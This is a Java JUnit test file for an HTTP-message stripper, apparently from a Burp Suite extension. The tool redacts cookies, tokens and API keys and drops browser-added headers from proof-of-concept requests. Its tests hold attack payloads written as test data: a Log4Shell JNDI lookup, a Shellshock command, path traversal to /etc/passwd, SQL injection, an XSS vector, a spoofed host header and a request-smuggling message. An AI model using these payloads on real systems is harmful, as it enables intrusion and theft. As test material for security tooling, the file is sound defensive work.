package com.flawtrail.burp.proof;

import static org.junit.jupiter.api.Assertions.assertEquals;

import com.flawtrail.burp.proof.StripHttp.Stripped;
import java.util.List;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

/** The cases of Flawtrail's own test (packages/core/test/http-message.test.ts there), and the keys. */
class StripHttpTest {
    private static final String REQUEST = """
        POST /api/v3/refunds?dry=0 HTTP/2
        Host: pay.nordlys.example
        Cookie: session=8f1c2; _ga=GA1.2.3
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36
        Sec-Ch-Ua: "Chromium";v="150", "Not?A_Brand";v="24"
        Sec-Fetch-Mode: cors
        Accept: */*
        Accept-Encoding: gzip, deflate, br
        Origin: https://portal.nordlys.example
        Referer: https://portal.nordlys.example/invoices
        Authorization: Bearer abc
        Content-Type: application/json
        Content-Length: 34
        X-Merchant: m_other

        {"cookie": "stays",
        User-Agent: in the body
        """;

    @Test
    void leavesOutCookiesKeysAndWhatABrowserAdds() {
        Stripped s = StripHttp.strip(REQUEST);
        assertEquals("""
            POST /api/v3/refunds?dry=0 HTTP/2
            Host: pay.nordlys.example
            Origin: https://portal.nordlys.example
            Authorization: Bearer …
            Content-Type: application/json
            X-Merchant: m_other

            {"cookie": "stays",
            User-Agent: in the body
            """, s.text());
        assertEquals(List.of("Cookie", "User-Agent", "Sec-Ch-Ua", "Sec-Fetch-Mode", "Accept", "Accept-Encoding", "Referer", "the value of Authorization", "Content-Length"), s.removed());
        // A second time there is nothing left to do.
        assertEquals(new Stripped(s.text(), List.of()), StripHttp.strip(s.text()));
    }

    @Test
    void keepsTheFlagsOfACookieAndWhatCanBeTheFinding() {
        Stripped s = StripHttp.strip("HTTP/1.1 200 OK\r\nDate: Sat, 26 Dec 2026 10:00:00 GMT\r\nServer: nginx/1.18.0\r\nX-Cache: HIT\r\nCache-Control: public\r\nSet-Cookie: session=8f1c2; Path=/; HttpOnly\r\nSet-Cookie: old=; Max-Age=0\r\nCF-Ray: 1\r\n\r\nhello");
        assertEquals("HTTP/1.1 200 OK\nServer: nginx/1.18.0\nX-Cache: HIT\nCache-Control: public\nSet-Cookie: session=…; Path=/; HttpOnly\nSet-Cookie: old=; Max-Age=0\n\nhello", s.text());
        assertEquals(List.of("Date", "the value of Set-Cookie", "CF-Ray"), s.removed());
        assertEquals(List.of(), StripHttp.strip(s.text()).removed());
    }

    @ParameterizedTest
    @ValueSource(strings = {"User-Agent: ${jndi:ldap://x.example/a}", "User-Agent: () { :; }; /bin/id", "Cookie: lang=../../etc/passwd", "Cookie: id=1' OR '1'='1", "Referer: https://x.example/<svg onload=alert(1)>", "X-Forwarded-Host: evil.example", "X-Api-Key: ' or 1=1--", "Authorization: Bearer ../../null"})
    void keepsAHeaderThatCarriesTheAttack(String line) {
        assertEquals("GET / HTTP/1.1\nHost: a\n" + line, StripHttp.strip("GET / HTTP/1.1\nHost: a\n" + line + "\nAccept: */*").text());
    }

    @Test
    void leavesTheLengthAloneWhenAMessageIsCutInTwoWays() {
        String smuggled = "POST / HTTP/1.1\nHost: a\nContent-Length: 6\nTransfer-Encoding: chunked\nConnection: keep-alive\n\n0\n\nG";
        assertEquals(new Stripped(smuggled, List.of()), StripHttp.strip(smuggled));
    }

    @Test
    void takesAValueThatGoesOnInTheNextLineWithIt() {
        assertEquals("GET / HTTP/1.1\nHost: a\n  still host\n[…]", StripHttp.strip("GET / HTTP/1.1\nCookie: a=1;\n  b=2\nHost: a\n  still host\n[…]").text());
        assertEquals("GET / HTTP/1.1\nX-Api-Key: …\nHost: a", StripHttp.strip("GET / HTTP/1.1\nX-Api-Key: first\n  second\nHost: a").text());
    }

    @ParameterizedTest
    @ValueSource(strings = {"", "GET / HTTP/1.1", "no message at all\nbut two lines"})
    void leavesWhatIsNoMessage(String text) {
        assertEquals(new Stripped(text, List.of()), StripHttp.strip(text));
    }

    @Test
    void hidesKeysInHeadersByTheirName() {
        Stripped s = StripHttp.strip("GET / HTTP/1.1\nX-Api-Key: k1\nX-CSRF-Token: t1\nProxy-Authorization: Basic YTpi\nX-Session-Id: 9\nApiKey: 3\nX-Auth-Mode: strict\nX-Monkey: banana\nAuthorization: …\nX-Amz-Security-Token: s\nX-Author: me");
        assertEquals("GET / HTTP/1.1\nX-Api-Key: …\nX-CSRF-Token: …\nProxy-Authorization: Basic …\nX-Session-Id: …\nApiKey: …\nX-Auth-Mode: strict\nX-Monkey: banana\nAuthorization: …\nX-Amz-Security-Token: …\nX-Author: me", s.text());
        assertEquals("HTTP/1.1 200 OK\nX-Auth-Token: …", StripHttp.strip("HTTP/1.1 200 OK\nX-Auth-Token: abc").text());
    }
}
